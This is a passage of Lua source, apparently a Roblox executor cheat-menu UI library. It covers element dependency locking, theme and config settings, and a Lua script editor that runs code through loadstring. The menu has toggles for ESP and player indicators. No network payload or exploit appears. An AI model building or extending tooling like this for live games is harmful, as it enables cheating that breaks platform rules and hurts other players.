            DependsOn = function(Target, Source)
                for Parent in Target.DependencyState.Parents do
                    if Parent == Source or DependsOn(Parent, Source) then
                        return true
                    end
                end
                return false
            end

            Refresh = function(Element)
                local State = Element.DependencyState
                local Locked = State.Forced

                if State.Locked ~= Locked then
                    State.Locked = Locked
                    for _, Overlay in State.Overlays do
                        Overlay.Instance.Visible = Locked
                    end
                    DimText(State, Locked)
                end

                if Element.OnChanged then
                    Element.OnChanged()
                end
            end

            Library.LinkElement = function(self, Parent, Child)
                if type(Parent) ~= "table" or type(Child) ~= "table" then
                    return
                end

                local ParentState, ChildState = Parent.DependencyState, Child.DependencyState
                if not ParentState or not ChildState or not Parent.OnChanged then
                    warn("[Library] Depends/Link only works with a Toggle as the parent")
                    return
                end

                if Parent == Child or DependsOn(Parent, Child) then
                    return
                end

                ParentState.Children[Child] = true
                ChildState.Parents[Parent] = true
                Refresh(Child)
            end

            local Register = function(Element, Roots, IsToggle)
                local State = { Locked = false, Forced = false, Parents = { }, Children = { }, Overlays = { }, Roots = Roots, Saved = { } }
                Element.DependencyState = State

                for _, Root in Roots do
                    TableInsert(State.Overlays, Instances:Create("TextButton", {
                        Theme = {BackgroundColor3 = "Background"},
                        Parent = Root,
                        Name = "\0",
                        Text = "",
                        AutoButtonColor = false,
                        Active = true,
                        Selectable = false,
                        Visible = false,
                        BorderSizePixel = 0,
                        BackgroundTransparency = LOCK_TRANSPARENCY,
                        Position = UDim2New(0, 0, 0, -3),
                        Size = UDim2New(1, 0, 1, 4),
                        ZIndex = LOCK_Z,
                        BackgroundColor3 = Library.Theme["Background"]
                    }))
                end

                function Element:SetLocked(Bool)
                    State.Forced = Bool == true
                    Refresh(Element)
                end

                function Element:IsLocked()
                    return State.Locked
                end

                if IsToggle then
                    Element.OnChanged = function()
                        for Child in State.Children do
                            Refresh(Child)
                        end
                    end

                    function Element:Link(...)
                        for _, Child in {...} do
                            Library:LinkElement(Element, Child)
                        end
                        return Element
                    end
                end
            end

            for _, Kind in {"Toggle", "Button", "Slider", "Dropdown", "Label", "Textbox", "Searchbox"} do
                local Original = Library.Sections[Kind]

                if Original then
                    Library.Sections[Kind] = function(self, Data, ...)
                        local Holder = self.Items["ElementsHolder"].Instance

                        local Before = { }
                        for _, Child in Holder:GetChildren() do
                            Before[Child] = true
                        end

                        local Element = Original(self, Data, ...)
                        if type(Element) ~= "table" then
                            return Element
                        end

                        local Roots = { }
                        for _, Child in Holder:GetChildren() do
                            if not Before[Child] and Child:IsA("GuiObject") then
                                TableInsert(Roots, Child)
                            end
                        end

                        Register(Element, Roots, Kind == "Toggle")

                        local Linked = false

                        if type(Data) == "table" then
                            local Depends = Data.Depends or Data.depends or Data.DependsOn or Data.dependson
                            if type(Depends) == "table" then
                                Linked = true
                                if Depends.DependencyState then
                                    Library:LinkElement(Depends, Element)
                                else
                                    for _, Parent in Depends do
                                        Library:LinkElement(Parent, Element)
                                    end
                                end
                            end
                        end

                        local Page = self.Page
                        local AutoAllowed = Library.AutoDepend ~= false
                            and not (type(Page) == "table" and Page.NoAutoDepend)
                            and not (type(Data) == "table" and (Data.AutoDepend == false or Data.autodepend == false))

                        if Kind == "Toggle" then
                            self.AutoDependParent = Element
                        elseif Kind == "Slider" or Kind == "Dropdown" or Kind == "Searchbox" or Kind == "Textbox" then
                            if AutoAllowed and not Linked and self.AutoDependParent then
                                Library:LinkElement(self.AutoDependParent, Element)
                            end
                        else
                            self.AutoDependParent = nil
                        end

                        return Element
                    end
                end
            end
        end
    end

    Library.CreateSettingsPage = function(self, Window, KeybindList, Watermark)
        local SettingsPage = Window:Page({Icon = "rbxassetid://124693018107383"})

        local TabIcons = {
            Menu = "rbxassetid://124693018107383",
            Configs = "rbxassetid://7992557358",
            Lua = "rbxassetid://86962395649126"
        }

        local MenuSubPage = SettingsPage:SubPage({Name = "Menu", Icon = TabIcons.Menu, IconSize = 34})
        local ConfigsSubPage = SettingsPage:SubPage({Name = "Configs", Icon = TabIcons.Configs, IconSize = 50})
        local LuaSubPage = SettingsPage:SubPage({Name = "Lua", Text = "Lua", TextSize = 16})

        MenuSubPage.NoAutoDepend = true
        ConfigsSubPage.NoAutoDepend = true
        LuaSubPage.NoAutoDepend = true

        local OpenSettingsTab = function(Sub)
            if not Window.IsOpen then
                Window:SetOpen(true)
            end
            for _, Value in Window.Pages do
                Value:Turn(Value == SettingsPage)
            end
            for _, Value in SettingsPage.SubPages do
                Value:Turn(Value == Sub)
            end
        end

        do
            local MenuSection = MenuSubPage:Section({Name = "Menu"}) do
                Library.MenuSectionObj = MenuSection
                local PanelsSection = MenuSection

                MenuSection:Toggle({Name = "Keybind List", Flag = "Keybind List", Default = true, Callback = function(Value)
                    KeybindList:SetVisibility(Value)
                end})

                MenuSection:Toggle({Name = "Watermark", Flag = "Watermark", Default = true, Callback = function(Value)
                    Watermark:SetVisibility(Value)
                end})

                if Library.IndicatorObj then
                    PanelsSection:Toggle({Name = "Player Indicator", Flag = "Player Indicator", Default = true, Callback = function(Value)
                        Library.IndicatorObj:SetVisibility(Value)
                    end})
                end

                if Library.InventoryObj then
                    PanelsSection:Toggle({Name = "Inventory Viewer", Flag = "Inventory Viewer", Default = true, Callback = function(Value)
                        Library.InventoryObj:SetVisibility(Value)
                    end})

                    Library.SetFlags["Hotbar"] = Library.SetFlags["Inventory Viewer"]
                end

                if Library.PreviewObj and not Library.PreviewObj.Docked then
                    PanelsSection:Toggle({Name = "ESP Preview", Flag = "ESP Preview", Default = false, Callback = function(Value)
                        Library.PreviewObj:SetVisibility(Value)
                    end})
                end

                MenuSection:Label("Menu Keybind"):Keybind({
                    Name = "UI",
                    Flag = "MenuKeybind",
                    Mode = "Toggle",
                    Default = Library.MenuKeybind,
                    Callback = function()
                        Library.MenuKeybind = Library.Flags["MenuKeybind"].Key
                    end
                })

                MenuSection:Slider({
                    Name = "Animation speed",
                    Flag = "Animation speed",
                    Default = Library.FadeSpeed,
                    Min = 0,
                    Max = 2,
                    Decimals = 0.01,
                    Callback = function(Value)
                        Library.FadeSpeed = Value
                    end
                })

                MenuSection:Slider({
                    Name = "Rainbow speed",
                    Flag = "Rainbow speed",
                    Default = Library.RainbowSpeed,
                    Min = 0.05,
                    Max = 1,
                    Decimals = 0.01,
                    Callback = function(Value)
                        Library.RainbowSpeed = Value
                    end
                })

                MenuSection:Slider({
                    Name = "Notification time",
                    Flag = "Notification time",
                    Default = Library.NotifTime,
                    Min = 1,
                    Max = 15,
                    Decimals = 0.5,
                    Suffix = " s",
                    Callback = function(Value)
                        Library.NotifTime = Value
                    end
                })

                Library.FinishMenu = function()
                    task.spawn(function()
                        Library:SetUIFont("Pixel Arial")
                        Library:SetUIFontSize(10)
                    end)

                    MenuSection:Button({Name = "Unload", Callback = function()
                        Library:Unload()
                    end})
                end
            end
        end

        do
            local ThemingSection = MenuSubPage:Section({Name = "Theme"}) do
                local ColorsSection = ThemingSection
                local ThemeDefaults = { }
                for Name, Value in Library.Theme do
                    ThemeDefaults[Name] = Value
                end

                ThemingSection:Label("Accent Color"):Colorpicker({
                    Flag = "AccentColor",
                    Default = Library.Theme.Accent,
                    Alpha = 0,
                    Callback = function(Value)
                        local Dark = Value:Lerp(Color3.new(0, 0, 0), 0.35)
                        Library.Theme.Accent = Value
                        Library.Theme["Dark Accent"] = Dark
                        Library.Theme["Glow"] = Value
                        Library:ChangeTheme("Accent", Value)
                        Library:ChangeTheme("Dark Accent", Dark)
                        Library:ChangeTheme("Glow", Value)

                        local SetGlow = Library.SetFlags["GlowColor"]
                        if SetGlow then
                            SetGlow(Value)
                        end
                    end
                })

                ThemingSection:Label("Glow Color"):Colorpicker({
                    Flag = "GlowColor",
                    Default = Library.Theme.Glow,
                    Alpha = 0,
                    Callback = function(Value)
                        Library.Theme["Glow"] = Value
                        Library:ChangeTheme("Glow", Value)
                    end
                })

                for Index, Name in {"Border", "Outline", "Background", "Inline", "Text", "Inactive Text", "Element", "Element 2", "Hovered Element", "Warning"} do
                    ColorsSection:Label(Name):Colorpicker({
                        Flag = Name .. "Theming",
                        Default = Library.Theme[Name],
                        Alpha = 0,
                        Callback = function(Value)
                            Library.Theme[Name] = Value
                            Library:ChangeTheme(Name, Value)
                        end
                    })
                end

                ThemingSection:Button({
                    Name = "Reset colors",
                    Callback = function()
                        local SetAccent = Library.SetFlags["AccentColor"]
                        if SetAccent then
                            SetAccent(ThemeDefaults["Accent"])
                        end

                        local SetGlow = Library.SetFlags["GlowColor"]
                        if SetGlow then
                            SetGlow(ThemeDefaults["Glow"])
                        end

                        for _, Name in {"Border", "Outline", "Background", "Inline", "Text", "Inactive Text", "Element", "Element 2", "Hovered Element", "Warning"} do
                            local SetColor = Library.SetFlags[Name .. "Theming"]
                            if SetColor then
                                SetColor(ThemeDefaults[Name])
                            end
                        end
                    end
                })
            end
        end

        do
            local ConfigsSection = ConfigsSubPage:Section({Name = "Configs"}) do
                local ConfigName
                local ConfigSelected

                local ConfigsSearchbox = ConfigsSection:Searchbox({
                    Name = "Configs list",
                    Flag = "Configs list",
                    Multi = false,
                    Items = { },
                    Callback = function(Value)
                        ConfigSelected = Value
                    end
                })

                ConfigsSection:Textbox({
                    Name = "Config name",
                    Default = "",
                    Flag = "ConfigName",
                    Placeholder = "...",
                    Callback = function(Value)
                        ConfigName = Value
                    end
                })

                ConfigsSection:Button({
                    Name = "Create",
                    Callback = function()
                        if ConfigName ~= "" then
                            if not isfile(Library.Folders.Configs .. "/" .. ConfigName .. ".json") then
                                writefile(Library.Folders.Configs .. "/" .. ConfigName .. ".json", Library:GetConfig())
                                Library:RefreshConfigsList(ConfigsSearchbox)
                            end
                        end
                    end
                })

                ConfigsSection:Button({
                    Name = "Delete",
                    Callback = function()
                        if ConfigSelected ~= nil then
                            delfile(Library.Folders.Configs .. "/" .. ConfigSelected .. ".json")
                            Library:RefreshConfigsList(ConfigsSearchbox)
                        end
                    end
                })

                ConfigsSection:Button({
                    Name = "Load",
                    Callback = function()
                        if ConfigSelected ~= nil then
                            local Success, Result = Library:LoadConfig(readfile(Library.Folders.Configs .. "/" .. ConfigSelected .. ".json"))
                            if Success then
                            else
                                Library:Alert("error", "failed to load " .. ConfigSelected .. ".json")
                            end
                        end
                    end
                })

                ConfigsSection:Button({
                    Name = "Save",
                    Callback = function()
                        if ConfigSelected ~= nil then
                            writefile(Library.Folders.Configs .. "/" .. ConfigSelected .. ".json", Library:GetConfig())
                        end
                    end
                })

                ConfigsSection:Button({
                    Name = "Refresh",
                    Callback = function()
                        Library:RefreshConfigsList(ConfigsSearchbox)
                    end
                })

                Library:RefreshConfigsList(ConfigsSearchbox)
            end
        end

        do
            Library.LuaEnv = Library.LuaEnv or { }

            local Globals = getfenv(1)
            local Running = { }
            local Keep = false
            local Code, ScriptName, Selected = "", "", nil
            local CodeBox, ScriptList

            local Path = function(Name)
                return Library.Folders.Scripts .. "/" .. Name .. ".lua"
            end

            local Notify = function(Text, Time)
                task.spawn(function()
                    Library:Notification(tostring(Text), Time or 4, Library.Theme.Accent)
                end)
            end

            local ResolveIcon = function(Icon)
                if type(Icon) == "number" then
                    return "rbxassetid://" .. Icon
                end
                if type(Icon) == "string" then
                    if Library.Icons[Icon] then
                        return Library:GetIcon(Icon)
                    end
                    if Icon:match("^%d+$") then
                        return "rbxassetid://" .. Icon
                    end
                end
                return Icon
            end

            local RemoveSubPage = function(Sub)
                local Parent = Sub.Page
                local WasActive = Sub.Active
                local Index = table.find(Parent.SubPages, Sub)
                if Index then
                    table.remove(Parent.SubPages, Index)
                end
                Sub.Items["Inactive"].Instance:Destroy()
                Sub.Items["PageContent"].Instance:Destroy()
                if WasActive and Parent.SubPages[1] then
                    Parent.SubPages[1]:Turn(true)
                end
            end

            local Destroy = function(Inst)
                for _, Function in Inst.Cleanups do pcall(Function) end
                for _, Connection in Inst.Connections do pcall(function() Connection:Disconnect() end) end
                for _, Sub in Inst.SubPages do pcall(RemoveSubPage, Sub) end
                for _, Section in Inst.Sections do pcall(function() Section.Items["Outline"].Instance:Destroy() end) end
                for _, Flag in Inst.Flags do
                    Library.Flags[Flag] = nil
                    Library.SetFlags[Flag] = nil
                end
                local Index = table.find(Running, Inst)
                if Index then
                    table.remove(Running, Index)
                end
            end

            local ClearAll = function()
                for _, Inst in table.clone(Running) do
                    Destroy(Inst)
                end
            end

            local ELEMENTS = {"Toggle", "Slider", "Dropdown", "Button", "Label", "Textbox", "Searchbox"}

            local BuildUI = function(Inst)
                local UI = { }

                local FirstPage = function()
                    for _, Candidate in Window.Pages do
                        if Candidate ~= SettingsPage then
                            return Candidate
                        end
                    end
                    error("no page found", 3)
                end

                local WrapTab = function(Sub)
                    local Tab = setmetatable({ }, {__index = Sub})
                    local Auto

                    function Tab:Section(Data)
                        if type(Data) == "string" then Data = {Name = Data} end
                        local Section = Sub:Section(Data or { })
                        TableInsert(Inst.Sections, Section)
                        return Section
                    end

                    for _, Kind in ELEMENTS do
                        Tab[Kind] = function(_, ...)
                            if not Auto then Auto = Tab:Section(Sub.Name) end
                            return Auto[Kind](Auto, ...)
                        end
                    end
                    return Tab
                end

                UI.Tab = function(_, Data)
                    if type(Data) == "string" then Data = {Name = Data} end
                    Data = Data or { }

                    local TabPage = FirstPage()
                    local TabHeight = tonumber(Data.Height or Data.height) or 49

                    local Available = Window.Items["PageHolder"].Instance.AbsoluteSize.Y
                    if Available <= 0 then
                        Available = Window.Items["MainFrame"].Instance.Size.Y.Offset - 84
                    end

                    local Used = 0
                    for _, Other in TabPage.SubPages do
                        local Button = Other.Items["Inactive"].Instance
                        local Size = Button.AbsoluteSize.Y
                        if Size <= 0 then
                            Size = Button.Size.Y.Offset
                        end
                        Used += Size
                    end

                    if Used + TabHeight > Available then
                        error(StringFormat("no space for more tabs (%d/%d px)", MathFloor(Used + TabHeight), MathFloor(Available)), 2)
                    end

                    local Sub = TabPage:SubPage({
                        Name = Data.Name or Data.name or "Tab",
                        Text = Data.Text or Data.text,
                        Icon = ResolveIcon(Data.Icon or Data.icon),
                        IconSize = Data.IconSize or Data.iconsize
                    })
                    Sub.Items["Inactive"].Instance.Size = UDim2New(1, 0, 0, TabHeight)
                    if Data.AutoDepend == false then Sub.NoAutoDepend = true end
                    TableInsert(Inst.SubPages, Sub)
                    return WrapTab(Sub)
                end

                local AutoTab, AutoSection
                for _, Kind in ELEMENTS do
                    UI[Kind] = function(_, ...)
                        if not AutoTab then AutoTab = UI:Tab(Inst.Name) end
                        if not AutoSection then AutoSection = AutoTab:Section(Inst.Name) end
                        return AutoSection[Kind](AutoSection, ...)
                    end
                end

                UI.Section = function(_, Data)
                    if not AutoTab then AutoTab = UI:Tab(Inst.Name) end
                    return AutoTab:Section(Data)
                end

                return UI
            end

            local BuildEnv = function(Inst, UI)
                local Env = {
                    UI = UI,
                    Library = Library,
                    Flags = Library.Flags,
                    Env = Library.LuaEnv,
                    Notify = Notify,
                    Alert = function(Kind, Text, Duration)
                        Library:Alert(Kind, Text, Duration)
                    end,

                    Connect = function(Event, Function)
                        local Connection = Event:Connect(Function)
                        TableInsert(Inst.Connections, Connection)
                        return Connection
                    end,

                    Loop = function(Function)
                        local Connection = game:GetService("RunService").Heartbeat:Connect(Function)
                        TableInsert(Inst.Connections, Connection)
                        return Connection
                    end,

                    OnClear = function(Function)
                        TableInsert(Inst.Cleanups, Function)
                    end,

                    SetFlag = function(Flag, Value)
                        local Set = Library.SetFlags[Flag]
                        if Set then Set(Value) end
                    end
                }

                return setmetatable(Env, {
                    __index = function(_, Key)
                        local Value = Library.LuaEnv[Key]
                        if Value == nil then Value = getgenv()[Key] end
                        if Value == nil then Value = Globals[Key] end
                        return Value
                    end,
                    __newindex = function(_, Key, Value)
                        getgenv()[Key] = Value
                    end
                })
            end

            local Snapshot = function()
                local Set = { }
                for Key in Library.Flags do Set[Key] = true end
                for Key in Library.SetFlags do Set[Key] = true end
                return Set
            end

            local Run = function(Source, Name)
                Name = Name or "Script"

                for _, Other in table.clone(Running) do
                    if Other.Name == Name then
                        Destroy(Other)
                    end
                end

                local Inst = {Name = Name, Connections = { }, Cleanups = { }, SubPages = { }, Sections = { }, Flags = { }}
                TableInsert(Running, Inst)

                local Before = Snapshot()
                local Function, Error = loadstring(Source, "=" .. Inst.Name)
                if not Function then
                    Destroy(Inst)
                    Library:Alert("error", Error)
                    return false
                end

                setfenv(Function, BuildEnv(Inst, BuildUI(Inst)))
                local Success, Result = pcall(Function)

                for Key in Snapshot() do
                    if not Before[Key] then
                        TableInsert(Inst.Flags, Key)
                    end
                end

                if not Success then
                    Destroy(Inst)
                    Library:Alert("error", Result)
                    return false
                end
                return true
            end

            Library.RunLua = function(self, Source, Name)
                return Run(Source, Name)
            end
            Library.LoadLua = function(self, Name)
                if isfile(Path(Name)) then
                    return Run(readfile(Path(Name)), Name)
                end
                return false
            end
            Library.ClearLua = ClearAll

            local Loaded = false
            local Current = nil

            local EditorSection = LuaSubPage:Section({Name = "Editor"})

            do
                local Title = EditorSection.Items["Text"].Instance
                Title.TextStrokeTransparency = 1
                local Pad = Title:FindFirstChildOfClass("UIPadding")
                if Pad then
                    Pad.PaddingLeft = UDimNew(0, 7)
                    Pad.PaddingRight = UDimNew(0, 7)
                end
            end

            local ElementsHolder = EditorSection.Items["ElementsHolder"].Instance

            local Toolbar = Instances:Create("Frame", {
                Parent = ElementsHolder,
                Name = "\0",
                BackgroundTransparency = 1,
                BorderColor3 = FromRGB(0, 0, 0),
                Size = UDim2New(1, 0, 0, 22),
                BorderSizePixel = 0,
                BackgroundColor3 = FromRGB(255, 255, 255)
            })

            Instances:Create("UIPadding", {
                Parent = Toolbar.Instance,
                Name = "\0",
                PaddingLeft = UDimNew(0, 17),
                PaddingRight = UDimNew(0, 8)
            })

            Instances:Create("UIListLayout", {
                Parent = Toolbar.Instance,
                Name = "\0",
                FillDirection = Enum.FillDirection.Horizontal,
                VerticalAlignment = Enum.VerticalAlignment.Center,
                Padding = UDimNew(0, 8),
                SortOrder = Enum.SortOrder.LayoutOrder
            })

            local MakeButton = function(Text, Callback)
                local Button = Instances:Create("TextButton", {
                    Theme = {BackgroundColor3 = "Element"},
                    Parent = Toolbar.Instance,
                    Name = "\0",
                    Text = "",
                    AutoButtonColor = false,
                    BackgroundColor3 = Library.Theme["Element"],
                    BorderColor3 = FromRGB(0, 0, 0),
                    BorderSizePixel = 0,
                    Size = UDim2New(0, 0, 1, -4),
                    AutomaticSize = Enum.AutomaticSize.X
                })
                Instances:Create("UIGradient", {
                    Parent = Button.Instance,
                    Name = "\0",
                    Rotation = 90,
                    Color = RGBSequence{RGBSequenceKeypoint(0, FromRGB(255, 255, 255)), RGBSequenceKeypoint(1, FromRGB(163, 163, 163))}
                })
                Instances:Create("UIStroke", {
                    Theme = {Color = "Outline"},
                    Parent = Button.Instance,
                    Name = "\0",
                    Color = Library.Theme["Outline"],
                    ApplyStrokeMode = Enum.ApplyStrokeMode.Border
                })
                Instances:Create("UIStroke", {
                    Theme = {Color = "Border"},
                    Parent = Button.Instance,
                    Name = "\0",
                    Color = Library.Theme["Border"],
                    ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
                    BorderOffset = UDimNew(0, 1)
                })
                local Label = Instances:Create("TextLabel", {
                    Theme = {TextColor3 = "Text"},
                    Parent = Button.Instance,
                    Name = "\0",
                    FontFace = Library.MenuFont,
                    Text = Text,
                    TextSize = 12,
                    TextColor3 = Library.Theme["Text"],
                    BorderColor3 = FromRGB(0, 0, 0),
                    BackgroundTransparency = 1,
                    BorderSizePixel = 0,
                    Size = UDim2New(0, 0, 1, 0),
                    AutomaticSize = Enum.AutomaticSize.X,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })
                Instances:Create("UIPadding", {
                    Parent = Label.Instance,
                    Name = "\0",
                    PaddingLeft = UDimNew(0, 10),
                    PaddingRight = UDimNew(0, 10)
                })
                Button:Connect("MouseEnter", function()
                    Button:Tween(nil, {BackgroundColor3 = Library.Theme["Hovered Element"]})
                end)
                Button:Connect("MouseLeave", function()
                    Button:Tween(nil, {BackgroundColor3 = Library.Theme["Element"]})
                end)
                Button:Connect("MouseButton1Click", function()
                    Label:Tween(nil, {TextColor3 = Library.Theme.Accent})
                    Library:SafeCall(Callback)
                    task.delay(0.1, function()
                        Label:Tween(nil, {TextColor3 = Library.Theme["Text"]})
                    end)
                end)
                return Button
            end

            local FileButton = MakeButton("File", function() end)
            local LoadButton = MakeButton("Load", function() end)
            local UnloadButton = MakeButton("Unload", function() end)
            local UnloadAllButton = MakeButton("Unload All", function() end)
            local SaveButton = MakeButton("Save", function() end)
            local RefreshButton = MakeButton("Refresh", function() end)
            local ClearButton = MakeButton("Clear", function() end)

            local StatusLabel = Instances:Create("TextLabel", {
                Theme = {TextColor3 = "Inactive Text"},
                Parent = Toolbar.Instance,
                Name = "\0",
                FontFace = Library.MenuFont,
                TextColor3 = Library.Theme["Inactive Text"],
                BorderColor3 = FromRGB(0, 0, 0),
                Text = "",
                Visible = false,
                Size = UDim2New(0, 0, 1, 0),
                AutomaticSize = Enum.AutomaticSize.X,
                BackgroundTransparency = 1,
                BorderSizePixel = 0,
                TextSize = 12,
                BackgroundColor3 = FromRGB(255, 255, 255)
            })

            Instances:Create("UIPadding", {
                Parent = StatusLabel.Instance,
                Name = "\0",
                PaddingLeft = UDimNew(0, 6)
            })

            local EditorWrap = Instances:Create("Frame", {
                Parent = ElementsHolder,
                Name = "\0",
                BackgroundTransparency = 1,
                BorderColor3 = FromRGB(0, 0, 0),
                Size = UDim2New(1, 0, 0, 240),
                BorderSizePixel = 0,
                BackgroundColor3 = FromRGB(255, 255, 255)
            })

            Instances:Create("UIPadding", {
                Parent = EditorWrap.Instance,
                Name = "\0",
                PaddingLeft = UDimNew(0, 17),
                PaddingRight = UDimNew(0, 8)
            })

            local Box = Instances:Create("Frame", {
                Theme = {BackgroundColor3 = "Background"},
                Parent = EditorWrap.Instance,
                Name = "\0",
                BorderColor3 = FromRGB(0, 0, 0),
                Size = UDim2New(1, 0, 1, 0),
                BorderSizePixel = 0,
                ClipsDescendants = true,
                BackgroundColor3 = Library.Theme["Background"]
            })

            Instances:Create("UIStroke", {
                Theme = {Color = "Outline"},
                Parent = Box.Instance,
                Name = "\0",
                Color = Library.Theme["Outline"],
                LineJoinMode = Enum.LineJoinMode.Miter,
                ApplyStrokeMode = Enum.ApplyStrokeMode.Border
            })

            Instances:Create("UIStroke", {
                Theme = {Color = "Border"},
                Parent = Box.Instance,
                Name = "\0",
                Color = Library.Theme["Border"],
                LineJoinMode = Enum.LineJoinMode.Miter,
                ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
                BorderOffset = UDimNew(0, 1)
            })

            local Scroll = Instances:Create("ScrollingFrame", {
                Parent = Box.Instance,
                Name = "\0",
                Active = true,
                AutomaticCanvasSize = Enum.AutomaticSize.Y,
                BorderSizePixel = 0,
                CanvasSize = UDim2New(0, 0, 0, 0),
                ScrollBarImageColor3 = FromRGB(0, 0, 0),
                MidImage = "rbxassetid://81680855285439",
                TopImage = "rbxassetid://81680855285439",
                BottomImage = "rbxassetid://81680855285439",
                BorderColor3 = FromRGB(0, 0, 0),
                ScrollBarThickness = 4,
                ScrollingDirection = Enum.ScrollingDirection.Y,
                Size = UDim2New(1, 0, 1, 0),
                BackgroundTransparency = 1,
                BackgroundColor3 = FromRGB(255, 255, 255)
            })

            Instances:Create("UIPadding", {
                Parent = Scroll.Instance,
                Name = "\0",
                PaddingTop = UDimNew(0, 4),
                PaddingBottom = UDimNew(0, 4),
                PaddingLeft = UDimNew(0, 6),
                PaddingRight = UDimNew(0, 10)
            })

            local Input = Instances:Create("TextBox", {
                Theme = {TextColor3 = "Text", PlaceholderColor3 = "Inactive Text"},
                Parent = Scroll.Instance,
                Name = "\0",
                FontFace = Library.MenuFont,
                TextColor3 = Library.Theme["Text"],
                PlaceholderColor3 = Library.Theme["Inactive Text"],
                PlaceholderText = "type your Lua code here",
                BorderColor3 = FromRGB(0, 0, 0),
                Text = "",
                MultiLine = true,
                ClearTextOnFocus = false,
                TextWrapped = true,
                TextSize = 12,
                TextXAlignment = Enum.TextXAlignment.Left,
                TextYAlignment = Enum.TextYAlignment.Top,
                Size = UDim2New(1, 0, 0, 0),
                AutomaticSize = Enum.AutomaticSize.Y,
                BackgroundTransparency = 1,
                BorderSizePixel = 0,
                BackgroundColor3 = FromRGB(255, 255, 255)
            })

            local InputConstraint = Instances:Create("UISizeConstraint", {
                Parent = Input.Instance,
                Name = "\0",
                MinSize = Vector2New(0, 0)
            })

            local FileList = Instances:Create("ScrollingFrame", {
                Theme = {BackgroundColor3 = "Inline", ScrollBarImageColor3 = "Accent"},
                Parent = Box.Instance,
                Name = "\0",
                Visible = false,
                Active = true,
                ZIndex = 10,
                AutomaticCanvasSize = Enum.AutomaticSize.Y,
                CanvasSize = UDim2New(0, 0, 0, 0),
                ScrollBarImageColor3 = Library.Theme["Accent"],
                MidImage = "rbxassetid://81680855285439",
                TopImage = "rbxassetid://81680855285439",
                BottomImage = "rbxassetid://81680855285439",
                ScrollBarThickness = 6,
                BorderColor3 = FromRGB(0, 0, 0),
                BorderSizePixel = 0,
                Position = UDim2New(0, 6, 0, 6),
                Size = UDim2New(1, -12, 0.7, 0),
                BackgroundColor3 = Library.Theme["Inline"]
            })

            Instances:Create("UIStroke", {
                Theme = {Color = "Outline"},
                Parent = FileList.Instance,
                Name = "\0",
                Color = Library.Theme["Outline"],
                ApplyStrokeMode = Enum.ApplyStrokeMode.Border
            })

            Instances:Create("UIListLayout", {
                Parent = FileList.Instance,
                Name = "\0",
                Padding = UDimNew(0, 0),
                SortOrder = Enum.SortOrder.LayoutOrder
            })

            Instances:Create("UIPadding", {
                Parent = FileList.Instance,
                Name = "\0",
                PaddingTop = UDimNew(0, 3),
                PaddingBottom = UDimNew(0, 3)
            })

            local EmptyLabel = Instances:Create("TextLabel", {
                Theme = {TextColor3 = "Inactive Text"},
                Parent = FileList.Instance,
                Name = "\0",
                FontFace = Library.MenuFont,
                TextColor3 = Library.Theme["Inactive Text"],
                BorderColor3 = FromRGB(0, 0, 0),
                Text = "no .lua files in " .. Library.Folders.Scripts,
                Size = UDim2New(1, 0, 0, 20),
                BackgroundTransparency = 1,
                BorderSizePixel = 0,
                TextSize = 12,
                ZIndex = 11,
                BackgroundColor3 = FromRGB(255, 255, 255)
            })

            local FileRows = { }

            local SetStatus = function(State)
                Loaded = State
                local Text = Loaded and "Loaded" or "Unloaded"
                if Current then
                    Text = Current .. ".lua  |  " .. Text
                end
                if #Running > 0 then
                    Text = Text .. "  |  " .. #Running .. " running"
                end
                StatusLabel.Instance.Text = Text
                StatusLabel.Instance.TextColor3 = Loaded and Library.Theme["Accent"] or Library.Theme["Inactive Text"]
            end

            local RefreshFiles = function()
                for _, Row in FileRows do
                    Row:Destroy()
                end
                FileRows = { }

                local Names = { }
                for _, File in listfiles(Library.Folders.Scripts) do
                    local Name = File:match("([^/\\]+)%.lua$")
                    if Name then
                        TableInsert(Names, Name)
                    end
                end
                table.sort(Names)

                EmptyLabel.Instance.Visible = #Names == 0

                for Index, Name in Names do
                    local Row = Instances:Create("TextButton", {
                        Theme = {TextColor3 = "Text"},
                        Parent = FileList.Instance,
                        Name = "\0",
                        FontFace = Library.MenuFont,
                        Text = Name,
                        TextColor3 = Library.Theme["Text"],
                        BorderColor3 = FromRGB(0, 0, 0),
                        BackgroundTransparency = 1,
                        BorderSizePixel = 0,
                        AutoButtonColor = false,
                        TextSize = 12,
                        TextXAlignment = Enum.TextXAlignment.Left,
                        Size = UDim2New(1, 0, 0, 20),
                        LayoutOrder = Index,
                        ZIndex = 11,
                        BackgroundColor3 = Library.Theme["Element"]
                    })

                    Instances:Create("UIPadding", {
                        Parent = Row.Instance,
                        Name = "\0",
                        PaddingLeft = UDimNew(0, 8)
                    })

                    Row:Connect("MouseEnter", function()
                        Row.Instance.BackgroundTransparency = 0
                    end)

                    Row:Connect("MouseLeave", function()
                        Row.Instance.BackgroundTransparency = 1
                    end)

                    Row:Connect("MouseButton1Click", function()
                        FileList.Instance.Visible = false
                        if isfile(Path(Name)) then
                            Current = Name
                            Input.Instance.Text = readfile(Path(Name))
                            SetStatus(Loaded)
                        end
                    end)

                    TableInsert(FileRows, Row.Instance)
                end
            end

            Library:Connect(Input.Instance:GetPropertyChangedSignal("Text"), function()
                Code = Input.Instance.Text
            end)

            FileButton:Connect("MouseButton1Click", function()
                if FileList.Instance.Visible then
                    FileList.Instance.Visible = false
                    return
                end
                RefreshFiles()
                FileList.Instance.Visible = true
            end)

            LoadButton:Connect("MouseButton1Click", function()
                FileList.Instance.Visible = false
                if Code == "" then
                    Library:Alert("error", "the editor is empty")
                    return
                end
                SetStatus(Run(Code, Current or "Script"))
            end)

            UnloadButton:Connect("MouseButton1Click", function()
                local Name = Current or "Script"
                local Found = false

                for _, Other in table.clone(Running) do
                    if Other.Name == Name then
                        Destroy(Other)
                        Found = true
                    end
                end

                if not Found then
                    Notify(Name .. " is not loaded", 3)
                end
                SetStatus(false)
            end)

            UnloadAllButton:Connect("MouseButton1Click", function()
                ClearAll()
                SetStatus(false)
            end)

            SaveButton:Connect("MouseButton1Click", function()
                if not Current then
                    local Index = 1
                    while isfile(Path("script_" .. Index)) do
                        Index += 1
                    end
                    Current = "script_" .. Index
                end
                writefile(Path(Current), Code)
                RefreshFiles()
                SetStatus(Loaded)
                Notify("saved " .. Current .. ".lua", 3)
            end)

            ClearButton:Connect("MouseButton1Click", function()
                Input.Instance.Text = ""
            end)

            RefreshButton:Connect("MouseButton1Click", function()
                RefreshFiles()
                Notify("found " .. #FileRows .. " lua file(s)", 3)
            end)

            Library.ClearLua = function()
                ClearAll()
